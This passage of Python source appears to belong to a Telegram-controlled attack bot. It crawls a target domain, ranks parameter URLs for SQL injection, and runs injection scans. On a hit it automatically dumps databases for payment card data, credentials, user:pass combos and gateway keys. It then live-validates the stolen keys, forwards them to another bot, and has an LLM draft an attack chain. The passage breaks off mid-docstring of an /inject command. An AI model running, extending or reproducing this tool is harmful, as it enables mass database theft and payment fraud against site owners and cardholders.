                        parse_mode="HTML",
                    )
                except Exception as e:
                    logger.error(f"Recursive crawl failed: {e}")
                    await update.message.reply_text(
                        f"⚠️ Recursive crawl error: {str(e)[:200]}", parse_mode="HTML"
                    )
            else:
                await update.message.reply_text(
                    "⚠️ Recursive crawler not enabled. Set deep_crawl_enabled=True.",
                    parse_mode="HTML",
                )

        total_pages_found = len(pages_crawled)

        await update.message.reply_text(
            f"✅ Crawl complete: <b>{total_pages_found}</b> pages | "
            f"<b>{len(discovered_param_urls)}</b> param URLs | "
            f"<b>{len(all_cookies)}</b> cookies",
            parse_mode="HTML",
        )

        # ═══════ PHASE 4: SQLi Testing — all param URLs + cookies + headers + POST ═══════
        # Merge discovered param URLs with sqli_candidates
        all_sqli_targets = set()
        for candidate in sqli_candidates:
            all_sqli_targets.add(candidate["url"])
        all_sqli_targets.update(discovered_param_urls)

        # Sort by priority (id, cat, pid params first)
        def _sqli_priority(u):
            qs = _urlparse(u).query.lower()
            score = 0
            high_params = [
                "id",
                "cat",
                "pid",
                "item",
                "product",
                "page",
                "article",
                "news",
                "view",
                "category",
                "show",
                "select",
                "report",
                "action",
            ]
            for hp in high_params:
                if f"{hp}=" in qs:
                    score += 10
            if "search" in qs or "query" in qs or "q=" in qs:
                score += 6
            return score

        sorted_targets = sorted(all_sqli_targets, key=_sqli_priority, reverse=True)
        max_sqli_test = 50  # Test up to 50 URLs
        targets_to_test = sorted_targets[:max_sqli_test]

        if targets_to_test:
            for idx, target_url in enumerate(targets_to_test):
                try:
                    # Extract cookies for this specific URL too
                    if p.config.cookie_extraction_enabled and target_url not in [url]:
                        try:
                            tjar = await p.sqli_scanner.extract_cookies(
                                target_url, session
                            )
                            if tjar.cookies:
                                for name, value in tjar.cookies.items():
                                    if name not in all_cookies:
                                        all_cookies[name] = value
                                        p.db.add_cookie(
                                            target_url, name, value, "sqli_scan"
                                        )
                                for name, value in tjar.b3_cookies.items():
                                    if name not in all_b3_cookies:
                                        all_b3_cookies[name] = value
                                        p.db.add_b3_cookie(target_url, name, value)
                        except Exception as e:
                            logger.debug(f"adding B3 cookies to DB: {e}")

                    results = await p.sqli_scanner.scan(
                        target_url, session, waf_name=waf_name
                    )
                    sqli_tested += 1

                    if results:
                        for r in results:
                            all_sqli_results.append(
                                {
                                    "url": r.url,
                                    "param": r.parameter,
                                    "technique": r.technique,
                                    "injection_type": r.injection_type,
                                    "injection_point": getattr(
                                        r, "injection_point", "url"
                                    ),
                                    "dbms": r.dbms or "Unknown",
                                    "column_count": r.column_count,
                                    "db_version": r.db_version,
                                    "current_db": r.current_db,
                                    "current_user": r.current_user,
                                }
                            )

                            # Track
                            p.vulnerable_urls.append(
                                {
                                    "url": r.url,
                                    "param": r.parameter,
                                    "type": r.injection_type,
                                    "dbms": r.dbms,
                                    "injection_point": getattr(
                                        r, "injection_point", "url"
                                    ),
                                    "time": datetime.now().isoformat(),
                                }
                            )
                            p.db.add_vulnerable_url(
                                {
                                    "url": r.url,
                                    "param": r.parameter,
                                    "type": r.injection_type,
                                    "dbms": r.dbms,
                                    "injection_point": getattr(
                                        r, "injection_point", "url"
                                    ),
                                    "time": datetime.now().isoformat(),
                                }
                            )

                            # Report
                            await p.reporter.report_sqli_vuln(
                                r.url,
                                r.parameter,
                                r.dbms or "Unknown",
                                r.injection_type,
                                {
                                    "db_version": r.db_version,
                                    "current_db": r.current_db,
                                    "column_count": r.column_count,
                                    "injection_point": getattr(
                                        r, "injection_point", "url"
                                    ),
                                    "source": "/scan",
                                },
                                port_data=all_port_results if all_port_results else None,
                            )

                            # ═══════ PHASE 5: Auto-Dump (full pipeline) ═══════
                            # Uses auto_dump() — same pipeline as the dorker:
                            #   union → multi-union → error → blind fallback
                            #   deep-parse → combos → validate keys → files → Telegram
                            if p.config.dumper_enabled and p.auto_dumper:
                                await update.message.reply_text(
                                    f"💉 <b>Injectable!</b> {r.injection_type}-based SQLi\n"
                                    f"Param: <code>{r.parameter}</code> ({getattr(r, 'injection_point', 'url')})\n"
                                    f"DBMS: {r.dbms or 'Unknown'} | Columns: {r.column_count}\n"
                                    f"🔄 Running full dump pipeline (union → error → blind)...",
                                    parse_mode="HTML",
                                )

                                try:
                                    parsed = await p.auto_dumper.auto_dump(
                                        r, session, waf_name=waf_name
                                    )

                                    if parsed and (parsed.total_rows > 0 or parsed.cards or parsed.gateway_keys):
                                        dump_info = {
                                            "url": r.url,
                                            "param": r.parameter,
                                            "type": parsed.source or r.injection_type,
                                            "dbms": r.dbms or "Unknown",
                                            "tables": len(parsed.tables_dumped),
                                            "total_rows": parsed.total_rows,
                                            "cards": len(parsed.cards),
                                            "credentials": len(parsed.credentials),
                                            "gateway_keys": len(parsed.gateway_keys),
                                            "secrets": len(parsed.secrets),
                                            "valid_keys": len(parsed.valid_keys),
                                            "files": parsed.files,
                                        }
                                        all_dump_results.append(dump_info)

                                        # Track cards
                                        if parsed.cards:
                                            p.found_cards.extend(parsed.cards)
                                            for card in parsed.cards:
                                                p.db.add_card_data(r.url, card)

                                        # Track gateway keys
                                        for key_entry in parsed.gateway_keys:
                                            for col, val in key_entry.items():
                                                p.found_gateways.append({
                                                    "url": r.url,
                                                    "type": f"db_{col}",
                                                    "value": val,
                                                    "source": f"auto_dump_{parsed.source}",
                                                    "time": datetime.now().isoformat(),
                                                })
                                                p.db.add_gateway_key(
                                                    r.url, f"db_{col}", val,
                                                    source=f"auto_dump_{parsed.source}",
                                                )

                                        # Track valid keys
                                        for vk in parsed.valid_keys:
                                            p.found_gateways.append({
                                                "url": r.url,
                                                "type": vk.get("type", "validated_key"),
                                                "value": vk.get("value", ""),
                                                "source": "auto_dump_validated",
                                                "time": datetime.now().isoformat(),
                                            })

                                        # Track secrets
                                        for sec in parsed.secrets:
                                            p.found_secrets.append({
                                                "url": r.url,
                                                "type": sec.get("type", "dump_secret"),
                                                "value": str(sec.get("value", ""))[:200],
                                                "source": f"auto_dump_{parsed.source}",
                                                "time": datetime.now().isoformat(),
                                            })

                                        # Feed to Mady
                                        if p.mady_feeder:
                                            try:
                                                p.mady_feeder.feed_dump(
                                                    r.url, r.dbms or "Unknown",
                                                    "N/A",
                                                    tables=len(parsed.tables_dumped),
                                                    rows=parsed.total_rows,
                                                    cards=len(parsed.cards),
                                                    credentials=len(parsed.credentials),
                                                    gateway_keys=len(parsed.gateway_keys),
                                                    dump_type=parsed.source or r.injection_type,
                                                    source="scan_auto_dump",
                                                )
                                            except Exception as e:
                                                logger.debug(f"storing auto-dump results: {e}")

                                        # User-facing summary
                                        dump_text = (
                                            f"📦 <b>Dump Complete!</b> ({parsed.source})\n"
                                            f"DBMS: {r.dbms or 'Unknown'}\n"
                                            f"Tables: {len(parsed.tables_dumped)} | Rows: {parsed.total_rows}\n"
                                        )
                                        if parsed.cards:
                                            dump_text += f"💳 <b>Card Data: {len(parsed.cards)} entries</b>\n"
                                        if parsed.credentials:
                                            dump_text += f"🔐 Credentials: {len(parsed.credentials)}\n"
                                        if parsed.gateway_keys:
                                            dump_text += f"🔑 Gateway Keys: {len(parsed.gateway_keys)}\n"
                                        if parsed.valid_keys:
                                            dump_text += f"✅ Validated Keys: {len(parsed.valid_keys)}\n"
                                        if parsed.secrets:
                                            dump_text += f"🔍 Secrets: {len(parsed.secrets)}\n"
                                        if parsed.hashes:
                                            dump_text += f"#️⃣ Hashes: {len(parsed.hashes)}\n"
                                        if parsed.combos_user_pass:
                                            dump_text += f"📋 Combos: {len(parsed.combos_user_pass)} user:pass\n"
                                        if parsed.files:
                                            dump_text += f"📁 Files: {', '.join(parsed.files.keys())}\n"
                                        await update.message.reply_text(
                                            dump_text, parse_mode="HTML"
                                        )
                                    else:
                                        all_dump_results.append({
                                            "url": r.url,
                                            "param": r.parameter,
                                            "type": r.injection_type,
                                            "dbms": r.dbms or "Unknown",
                                            "tables": 0,
                                            "total_rows": 0,
                                            "cards": 0,
                                            "credentials": 0,
                                            "gateway_keys": 0,
                                        })
                                        await update.message.reply_text(
                                            f"⚠️ SQLi confirmed but no card/payment data extracted.\n"
                                            f"Type: {r.injection_type} | DBMS: {r.dbms or 'Unknown'}",
                                            parse_mode="HTML",
                                        )

                                except Exception as dump_err:
                                    logger.error(f"Auto-dump error in /scan: {dump_err}")
                                    await update.message.reply_text(
                                        f"⚠️ Injection confirmed but dump failed: {str(dump_err)[:200]}",
                                        parse_mode="HTML",
                                    )

                    # Progress every 10 targets
                    if (idx + 1) % 10 == 0:
                        await update.message.reply_text(
                            f"🔓 SQLi progress: {idx + 1}/{len(targets_to_test)} tested | "
                            f"Found: {len(all_sqli_results)} vulns",
                            parse_mode="HTML",
                        )

                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    continue

        # Save state
        p._save_state()

    # ═══ v9.6: LLM false-positive validation on aggregated secrets ═══
    if all_secrets:
        try:
            all_secrets = await p.secret_extractor.llm_validate_secrets(all_secrets)
        except Exception as _llm_err:
            logger.debug(f"[LLM] Secret validation skipped: {_llm_err}")

    # v9.1: Report gateway secrets ONLY after live API validation
    for secret in all_secrets:
        if secret.category == "gateway":
            # ── Live-validate before posting ──
            _scan_is_live = None
            if p.key_validator:
                _det = p.key_validator.detect_keys(secret.value)
                if _det:
                    try:
                        _kv_r = await p.key_validator.validate_and_report(
                            _det[0]["type"], _det[0]["value"], source_url=secret.url,
                        )
                        _scan_is_live = _kv_r.is_live
                        if not _kv_r.is_live:
                            logger.info(f"🔴 Dead scan key filtered: {secret.type} from {secret.url[:50]}")
                    except Exception as e:
                        logger.debug(f"Scan key validation failed: {e}")

            # Only store in DB if live or unvalidated — purge dead scan keys
            if _scan_is_live is not False:
                p.found_gateways.append(
                    {
                        "url": secret.url,
                        "type": secret.type,
                        "value": secret.value,
                        "time": datetime.now().isoformat(),
                        "is_live": _scan_is_live,
                    }
                )
                p.db.add_gateway_key(
                    secret.url,
                    secret.type,
                    secret.value,
                    source="scan_command",
                    confidence=secret.confidence,
                )
            else:
                logger.info(f"🗑️ Purged dead scan key from DB: {secret.type} from {secret.url[:50]}")
            # Only Telegram if validated live (validate_and_report already sent for live)
            if _scan_is_live is True:
                pass  # Already reported by validate_and_report
            elif _scan_is_live is None:
                # No validator for this type — post as-is if it's a real key
                if (
                    secret.type not in _SKIP_GATEWAY_TYPES
                    and secret.value
                    and len(secret.value.strip()) >= 8
                    and p.reporter
                ):
                    try:
                        await p.reporter.report_secret(
                            secret.url,
                            secret.type,
                            getattr(secret, "key_name", secret.type),
                            secret.value,
                            confidence=secret.confidence,
                            category=secret.category,
                        )
                    except Exception as _re:
                        logger.debug(f"Scan gateway report error: {_re}")
                else:
                    logger.info(f"⏭️ Unvalidated scan gateway held back: {secret.type} from {secret.url[:50]}")
            # Feed to Mady bot only if live
            if p.mady_feeder and _scan_is_live is True:
                try:
                    p.mady_feeder.feed_gateway(
                        secret.url,
                        secret.type,
                        secret.value,
                        extra={"confidence": secret.confidence, "is_live": True},
                        source="scan_gateway_report",
                    )
                except Exception as e:
                    logger.debug(f"gateway report to DB: {e}")
        # Non-gateway API secrets — validate before feeding to Mady
        elif p.mady_feeder:
            _ng_is_live = None
            if p.key_validator:
                _det = p.key_validator.detect_keys(secret.value)
                if _det:
                    try:
                        _kv_r = await p.key_validator.validate_and_report(
                            _det[0]["type"], _det[0]["value"], source_url=secret.url,
                        )
                        _ng_is_live = _kv_r.is_live
                    except Exception as e:
                        logger.debug(f"Non-gateway scan validation: {e}")
            if _ng_is_live is True:
                try:
                    p.mady_feeder.feed_gateway(
                        secret.url,
                        secret.type,
                        secret.value,
                        extra={
                            "confidence": secret.confidence,
                            "category": secret.category,
                            "is_live": True,
                        },
                        source="scan_non_gateway",
                    )
                except Exception as e:
                    logger.debug(f"non-gateway secret to DB: {e}")

    # ═══════ BUILD FINAL REPORT ═══════
    text = f"━━━━━━━━━━━━━━━━━━━━\n🔍 <b>Full Domain Scan Report</b>\n━━━━━━━━━━━━━━━━━━━━\n"
    text += f"🌐 Target: <code>{url}</code>\n"
    text += f"📄 Pages Crawled: {total_pages_found}\n"
    text += f"🔗 Param URLs Found: {len(discovered_param_urls)}\n"
    text += f"🔓 SQLi Endpoints Tested: {sqli_tested}\n\n"

    # ── Cookies (compact summary — v9.0: suppress verbose listing) ──
    b3_names = {"x-b3-traceid", "x-b3-spanid", "x-b3-parentspanid", "x-b3-sampled", "x-b3-flags", "b3"}
    sess_patterns = ["sessid", "session", "phpsessid", "jsessionid", "asp.net", "connect.sid"]
    auth_patterns = ["token", "auth", "jwt", "csrf", "xsrf", "login"]
    _b3_count = sum(1 for n in all_cookies if n.lower() in b3_names)
    _sess_count = sum(1 for n in all_cookies if any(p in n.lower() for p in sess_patterns))
    _auth_count = sum(1 for n in all_cookies if any(p in n.lower() for p in auth_patterns))
    _regular_count = len(all_cookies) - _b3_count
    text += f"<b>🍪 Cookies:</b> {_regular_count} regular"
    if _b3_count:
        text += f" · 🔵 {_b3_count} B3"
    if _sess_count:
        text += f" · 🔐 {_sess_count} session"
    if _auth_count:
        text += f" · 🔑 {_auth_count} auth"
    text += "\n"
    if all_cookies:
        cookie_hints_batch = []
        for name, value in sorted(all_cookies.items()):
            hint = get_cookie_hint(name, value)
            if hint:
                cookie_hints_batch.append(hint)
        if cookie_hints_batch:
            text += "  <b>💡 Cookie Intelligence:</b>\n"
            for ch in cookie_hints_batch[:3]:
                text += f"  {ch}\n"
    else:
        text += "  None found\n"

    # v9.0: B3 trace summary only (no individual cookie values in Telegram)
    if all_b3_cookies:
        text += f"\n  🔵 <b>B3 Tracing: {len(all_b3_cookies)} cookies</b>\n"
    text += "\n"

    # ── SPA Intelligence ──
    if js_analysis_result and (
        js_analysis_result.api_endpoints
        or js_analysis_result.secrets
        or js_analysis_result.page_routes
    ):
        text += f"<b>🔬 SPA Intelligence:</b>\n"
        if detected_framework:
            text += f"  Framework: {detected_framework}"
            if js_analysis_result.build_tool:
                text += f" ({js_analysis_result.build_tool})"
            text += "\n"
        text += f"  JS files: {js_analysis_result.js_files_analyzed} ({js_analysis_result.total_js_bytes // 1024} KB)\n"
        if js_analysis_result.api_endpoints:
            text += f"  API endpoints: {len(js_analysis_result.api_endpoints)}\n"
        if js_analysis_result.secrets:
            text += f"  JS secrets: {len(js_analysis_result.secrets)}\n"
        if js_analysis_result.page_routes:
            text += f"  Routes: {len(js_analysis_result.page_routes)}\n"
        if js_analysis_result.graphql_endpoints:
            text += (
                f"  GraphQL: {', '.join(js_analysis_result.graphql_endpoints[:2])}\n"
            )
        if js_analysis_result.source_maps:
            text += f"  ⚠️ Source maps exposed: {len(js_analysis_result.source_maps)}\n"
        if js_analysis_result.env_vars:
            text += f"  Env vars leaked: {len(js_analysis_result.env_vars)}\n"
        text += "\n"

    if api_brute_result and api_brute_result.endpoints_found:
        text += f"<b>🔨 API Discovery:</b>\n"
        text += f"  Probed: {api_brute_result.endpoints_probed}\n"
        text += f"  Open: {len(api_brute_result.open_endpoints)}\n"
        text += f"  Auth-required: {len(api_brute_result.auth_endpoints)}\n"
        if api_brute_result.graphql_introspection:
            text += "  📊 GraphQL introspection OPEN\n"
        if api_brute_result.openapi_spec_url:
            text += f"  📋 OpenAPI spec: {api_brute_result.openapi_spec_url[:60]}\n"
            text += (
                f"  📋 Parsed endpoints: {len(api_brute_result.openapi_endpoints)}\n"
            )
        text += "\n"

    if spa_result and not spa_result.error:
        spa_items = (
            len(spa_result.forms)
            + len(spa_result.api_calls)
            + len(spa_result.param_urls)
        )
        if spa_items > 0:
            text += f"<b>🌐 SPA Rendering:</b>\n"
            if spa_result.forms:
                text += f"  Forms: {len(spa_result.forms)}\n"
            if spa_result.api_calls:
                text += f"  Intercepted API calls: {len(spa_result.api_calls)}\n"
            if spa_result.param_urls:
                text += f"  Param URLs: {len(spa_result.param_urls)}\n"
            if spa_result.internal_links:
                text += f"  Internal links: {len(spa_result.internal_links)}\n"
            text += "\n"

    # ── Platform ──
    if platform_info:
        if platform_info.get("platform"):
            text += f"<b>Platform:</b> {platform_info['platform']}\n"
        if platform_info.get("gateways"):
            text += f"<b>Gateways:</b> {', '.join(platform_info['gateways'])}\n"
        else:
            text += f"<b>Gateways:</b> ❌ None detected\n"
        if platform_info.get("form_type"):
            text += f"<b>Form Type:</b> {platform_info['form_type']}\n"
        text += f"AJAX: {'✅' if platform_info.get('has_ajax') else '❌'} | "
        text += f"Nonce: {'✅' if platform_info.get('has_nonce') else '❌'} | "
        text += f"Captcha: {'⚠️' if platform_info.get('has_captcha') else '✅ None'}\n\n"

    # ── WAF ──
    if waf_result:
        text += f"<b>🛡 Protection:</b>\n"
        parts = []
        if waf_result.get("name"):
            parts.append(f"WAF: {waf_result['name']}")
        if waf_result.get("cdn"):
            parts.append(f"CDN: {waf_result['cdn']}")
        if waf_result.get("bot_protection"):
            parts.append(f"Bot: {waf_result['bot_protection']}")
        if waf_result.get("cms"):
            parts.append(f"CMS: {waf_result['cms']}")
        text += "  " + " | ".join(parts) if parts else "  None"
        text += "\n"
        # WAF + CMS hints
        waf_hint = get_waf_hint(
            waf_name=waf_result.get("name", ""), cms_name=waf_result.get("cms", "")
        )
        if waf_hint:
            text += f"  💡 {waf_hint}\n"
        text += "\n"

    # ── Secrets ──
    if all_secrets:
        gateway_secrets = [s for s in all_secrets if s.category == "gateway"]
        other_secrets = [s for s in all_secrets if s.category != "gateway"]

        if gateway_secrets:
            text += f"<b>🔑 Gateway Keys ({len(gateway_secrets)}):</b>\n"
            for s in gateway_secrets:
                text += f"  <b>{s.key_name}</b>\n"
                text += f"  <code>{s.value[:80]}</code>\n"
                text += f"  📍 {s.url}\n"
                hint = get_secret_hint(s.type, s.value, s.key_name)
                if hint:
                    text += f"  {hint}\n"
                text += "\n"

        if other_secrets:
            text += f"<b>🔐 Other Secrets ({len(other_secrets)}):</b>\n"
            for s in other_secrets[:15]:
                text += f"  <b>{s.key_name}</b>: <code>{s.value[:50]}</code>\n"
                hint = get_secret_hint(s.type, s.value, s.key_name)
                if hint:
                    text += f"  {hint}\n"
            if len(other_secrets) > 15:
                text += f"  ... +{len(other_secrets) - 15} more\n"
            text += "\n"
    else:
        text += "🔐 No secrets/keys found.\n\n"

    # ── Endpoints ──
    total_endpoints = sum(len(v) for v in all_endpoints.values() if isinstance(v, list))
    if total_endpoints > 0:
        text += f"<b>🌐 Endpoints ({total_endpoints}):</b>\n"
        ep_labels = {
            "ajax_endpoints": "⚡ AJAX",
            "rest_api": "🔗 REST",
            "form_actions": "📝 Forms",
            "login_pages": "🔐 Login",
            "search_endpoints": "🔎 Search",
            "param_urls": "❓ Params",
            "file_upload": "📤 Upload",
            "admin_pages": "👤 Admin",
            "api_calls": "🌍 ExtAPI",
            "interesting_js": "📜 JS",
        }
        for key, label in ep_labels.items():
            eps = all_endpoints.get(key, [])
            if eps:
                text += f"  {label}: {len(eps)}\n"
        text += "\n"

    # ── SQLi ──
    if all_sqli_results:
        text += f"<b>🔓 SQL Injection ({len(all_sqli_results)}):</b>\n"
        sqli_hints_shown = set()
        for r in all_sqli_results:
            text += f"  ⚠️ <b>{r['technique']}</b> ({r['injection_type']}) via {r.get('injection_point', 'url')}\n"
            text += f"     Param: <code>{r['param']}</code> | DBMS: {r['dbms']}\n"
            if r.get("db_version"):
                text += f"     Version: {r['db_version']}\n"
            if r.get("current_db"):
                text += f"     DB: {r['current_db']}\n"
            text += f"     <code>{r['url'][:70]}</code>\n\n"
        # Aggregate SQLi hints by technique type (avoid duplicates)
        text += "  <b>💡 SQLi Intelligence:</b>\n"
        for r in all_sqli_results:
            tech = r.get("technique", "").lower()
            point = r.get("injection_point", "url").lower()
            hint_key = f"{tech}_{point}"
            if hint_key not in sqli_hints_shown:
                sqli_hints_shown.add(hint_key)
                sh = get_sqli_hint(tech, point)
                if sh:
                    text += f"  {sh}\n\n"
    elif sqli_tested > 0:
        text += f"🔓 Tested {sqli_tested} endpoints — none injectable\n\n"
    else:
        text += f"🔓 No testable endpoints found\n\n"

    # ── Dumps ──
    if all_dump_results:
        text += f"<b>📦 Data Dumps ({len(all_dump_results)}):</b>\n"
        for d in all_dump_results:
            text += f"  DB: {d.get('database', '?')} ({d.get('dbms', '?')})\n"
            text += f"  Tables: {d.get('tables', 0)} | Rows: {d.get('total_rows', 0)}\n"
            if d.get("cards", 0) > 0:
                text += f"  💳 Cards: {d['cards']}\n"
            if d.get("credentials", 0) > 0:
                text += f"  🔐 Credentials: {d['credentials']}\n"
            if d.get("gateway_keys", 0) > 0:
                text += f"  🔑 Gateway Keys: {d['gateway_keys']}\n"
            # Dump hint
            dump_h = get_dump_hint(
                tables_found=d.get("tables", 0),
                has_users=d.get("credentials", 0) > 0,
                has_cards=d.get("cards", 0) > 0,
                dbms=d.get("dbms", ""),
            )
            text += f"  💡 {dump_h}\n"
            text += "\n"

    # ── Ports (v3.10) ──
    port_buttons = []  # v3.6.5: clickable port access buttons
    if all_port_results:
        text += f"<b>🔌 Open Ports ({len(all_port_results)}):</b>\n"
        for pr in all_port_results:
            risk_icon = (
                "🔴"
                if pr["risk"] == "high"
                else ("🟡" if pr["risk"] == "medium" else "🟢")
            )
            text += f"  {risk_icon} <b>{pr['port']}</b> ({pr['service']}"
            if pr.get("version"):
                text += f" {pr['version']}"
            text += ")\n"

            # v3.6.5: Build clickable access buttons for browsable ports
            _p = pr["port"]
            _svc = pr["service"] or "?"
            HTTP_PORTS = {80, 8000, 8001, 8008, 8080, 8081, 8082, 8180, 8181, 8880, 3000, 5000, 5001, 7001, 8983, 9090, 50000, 50070, 9200, 5601, 5984, 8529, 15672, 28017, 10000}
            HTTPS_PORTS = {443, 8443, 4443, 9443, 2083, 2087}
            if _p in HTTPS_PORTS:
                port_buttons.append(InlineKeyboardButton(f"🔗 {_svc} :{_p}", url=f"https://{base_domain}:{_p}"))
            elif _p in HTTP_PORTS:
                port_buttons.append(InlineKeyboardButton(f"🔗 {_svc} :{_p}", url=f"http://{base_domain}:{_p}"))
            elif _p == 21:
                port_buttons.append(InlineKeyboardButton(f"📁 FTP :{_p}", url=f"ftp://{base_domain}:{_p}"))
            elif _p == 2082:
                port_buttons.append(InlineKeyboardButton(f"🖥 cPanel", url=f"http://{base_domain}:2082"))
            elif _p == 2086:
                port_buttons.append(InlineKeyboardButton(f"🖥 WHM", url=f"http://{base_domain}:2086"))

        # Only show hints for high-risk ports (max 3)
        high_risk = [pr for pr in all_port_results if pr["risk"] == "high"]
        for pr in high_risk[:3]:
            ph = get_port_hint(pr["port"])
            if ph:
                text += f"     💡 {ph}\n"
        text += "\n"

    # ── Contextual Intelligence (combined findings) ──
    ctx_hints = get_contextual_hints(
        url=url,
        cookies=all_cookies if all_cookies else None,
        secrets=all_secrets if all_secrets else None,
        waf=waf_result,
        endpoints=all_endpoints if all_endpoints else None,
    )
    if ctx_hints:
        text += "<b>🧠 Combined Intelligence:</b>\n"
        for ch in ctx_hints:
            text += f"{ch}\n\n"

    # ═══ v9.6: LLM cross-finding attack chain ═══
    try:
        from urllib.parse import urlparse as _urlparse_hint
        _hint_domain = _urlparse_hint(url).netloc or url
        # Collect all finding types present for this domain
        _finding_types = set()
        if result.get("sqli"):
            _finding_types.add("sqli")
        if all_secrets:
            _finding_types.add("secret")
        if result.get("xss"):
            _finding_types.add("xss")
        if result.get("ssrf"):
            _finding_types.add("ssrf")
        if result.get("ssti"):
            _finding_types.add("ssti")
        if result.get("lfi"):
            _finding_types.add("lfi")
        if result.get("nosql"):
            _finding_types.add("nosql")
        if result.get("cors"):
            _finding_types.add("cors")
        if all_cookies:
            _finding_types.add("session_cookies")
        if len(_finding_types) >= 2:
            _chain_html = await get_llm_attack_chain(
                _hint_domain, list(_finding_types),
            )
            if _chain_html:
                # Strip HTML tags for Telegram (it only supports basic HTML)
                import re as _re_hint
                _chain_text = _re_hint.sub(r'<br\s*/?>', '\n', _chain_html)
                _chain_text = _re_hint.sub(r'</?div>', '', _chain_text)
                text += f"\n{_chain_text}\n\n"
    except Exception as _chain_err:
        logger.debug(f"[LLM] Attack chain generation failed: {_chain_err}")

    text += "━━━━━━━━━━━━━━━━━━━━"

    # Split for Telegram limit — include port access buttons if available
    # v3.6.5: Attach clickable port buttons to the final message
    port_markup = None
    if port_buttons:
        # Layout: 2 buttons per row, max 20 buttons
        rows = [port_buttons[i:i+2] for i in range(0, min(len(port_buttons), 20), 2)]
        port_markup = InlineKeyboardMarkup(rows)

    if len(text) > 4000:
        parts = [text[i : i + 4000] for i in range(0, len(text), 4000)]
        for i, part in enumerate(parts):
            # Attach buttons to the last part only
            markup = port_markup if (i == len(parts) - 1) else None
            await update.message.reply_text(part, parse_mode="HTML", reply_markup=markup)
    else:
        await update.message.reply_text(text, parse_mode="HTML", reply_markup=port_markup)


async def cmd_deepscan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /deepscan — alias for /scan (full domain scan)."""
    if not await require_auth(update): return
    await cmd_scan(update, context)


async def cmd_recon(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /recon <domain> — full recon pipeline: subdomains + intel + ports + nuclei."""
    if not await require_auth(update): return
    if not context.args:
        await update.message.reply_text("Usage: /recon <domain>\nExample: /recon example.com")
        return

    if not HAS_RECON_PIPELINE:
        await update.message.reply_text("❌ Recon pipeline module not available.")
        return

    chat_id = update.effective_chat.id
    existing = scan_tasks.get(chat_id)
    if existing and not existing.done():
        await update.message.reply_text(
            "⚠️ A scan is already running. Use /stopscan to cancel it first."
        )
        return

    domain = context.args[0].strip().lower()
    # Strip protocol if provided
    if domain.startswith("http://"):
        domain = domain[7:]
    elif domain.startswith("https://"):
        domain = domain[8:]
    domain = domain.rstrip("/").split("/")[0]

    # SSRF protection
    if _is_internal_url(f"https://{domain}"):
        await update.message.reply_text("⛔ Scanning internal/private IPs is not allowed.")
        return

    await update.message.reply_text(
        f"🔍 <b>Recon Pipeline Starting</b>\n"
        f"<code>{domain}</code>\n\n"
        f"Stage 1: Subdomain Enum + Domain Intel + WAF Detection\n"
        f"Stage 2: Port Scan\n"
        f"Stage 3: Nuclei CVE Scan\n\n"
        f"Use /stopscan to cancel.",
        parse_mode="HTML",
    )

    async def _run_recon():
        try:
            p = get_pipeline()
            proxy = ""
            if p.proxy_manager:
                proxy = p.proxy_manager.get_proxy() or ""

            use_nuclei = p.nuclei_runner is not None
            config = ReconConfig(
                nuclei_scan=use_nuclei,
                crawl=False,
            )
            pipeline = ReconPipeline(config=config, proxy=proxy, db=p.db)

            async def _progress_cb(d: str, stage: str, pct: float):
                try:
                    await update.message.reply_text(
                        f"🔄 <b>{stage}</b> for <code>{d}</code>… {pct:.0%}",
                        parse_mode="HTML",
                    )
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    pass

            pipeline.progress_callback = _progress_cb

            result = await pipeline.run(domain)

            # Send summary
            summary = result.telegram_summary()
            await update.message.reply_text(summary, parse_mode="HTML")

            # If there are nuclei findings, send details
            if result.nuclei_findings and result.stages.get("nuclei") and result.stages["nuclei"].data:
                nuclei_data = result.stages["nuclei"].data
                findings = nuclei_data.get("findings_detail", [])
                if findings:
                    detail_lines = ["<b>Nuclei Details:</b>"]
                    for f in findings[:15]:
                        sev = f.get("severity", "?")
                        tmpl = f.get("template_id", "?")
                        cve = f.get("cve_id", "")
                        murl = f.get("matched_url", "")
                        cve_tag = f" ({cve})" if cve else ""
                        detail_lines.append(f"  • [{sev}] <code>{tmpl}</code>{cve_tag}\n    {murl}")
                    try:
                        await update.message.reply_text("\n".join(detail_lines), parse_mode="HTML")
                    except Exception as _exc:
                        logger.debug(f"Suppressed Exception: {_exc}")
                        pass

        except asyncio.CancelledError:
            await update.message.reply_text("🛑 Recon cancelled.")
        except Exception as e:
            logger.error(f"Recon task error: {e}")
            await update.message.reply_text(f"❌ Recon error: {str(e)[:200]}")
        finally:
            scan_tasks.pop(chat_id, None)

    task = asyncio.create_task(_run_recon())
    scan_tasks[chat_id] = task


async def cmd_credcheck(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /credcheck <email> — check email against breach databases.
    
    Usage:
        /credcheck user@example.com
        /credcheck user@example.com password123
    """
    if not await require_auth(update):
        return
    if not context.args:
        await update.message.reply_text(
            "Usage: /credcheck <email> [password]\n"
            "Example: /credcheck user@example.com\n"
            "Example: /credcheck user@example.com mypassword\n\n"
            "Checks HaveIBeenPwned for breach data.\n"
            "Password check uses k-anonymity (safe — only SHA-1 prefix is sent)."
        )
        return

    if not HAS_CREDENTIAL_TESTER:
        await update.message.reply_text("❌ Credential tester module not available.")
        return

    p = get_pipeline()
    if not p.credential_tester:
        await update.message.reply_text(
            "❌ Credential tester not initialized.\n"
            "Set credential_testing_enabled=True in config."
        )
        return

    email = context.args[0]
    password = context.args[1] if len(context.args) > 1 else None

    # Validate email format
    if "@" not in email or "." not in email:
        await update.message.reply_text("❌ Invalid email format.")
        return

    await update.message.reply_text(f"🔍 Checking <code>{email}</code> against breach databases...", parse_mode="HTML")

    try:
        result = await p.credential_tester.full_credential_check(email, password)
        text = p.credential_tester.format_breach_for_telegram(result)
        
        # Add password strength if provided
        if password:
            strength, score = password_strength(password)
            strength_emoji = {"weak": "🔴", "medium": "🟡", "strong": "🟢"}.get(strength, "⚪")
            text += f"\n\n{strength_emoji} Password strength: {strength} ({score:.0%})"
        
        await update.message.reply_text(text, parse_mode="HTML")
    except Exception as e:
        await update.message.reply_text(f"❌ Error: {str(e)[:200]}")
        logger.error(f"[/credcheck] Error: {e}")


async def cmd_inject(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /inject — manual SQL injection against a specific URL.

    Usage:
        /inject <url>
            Full auto-scan + auto-dump on the URL. Tests all params with
            error, union, boolean, time, stacked, ORDER BY, cookie, header,
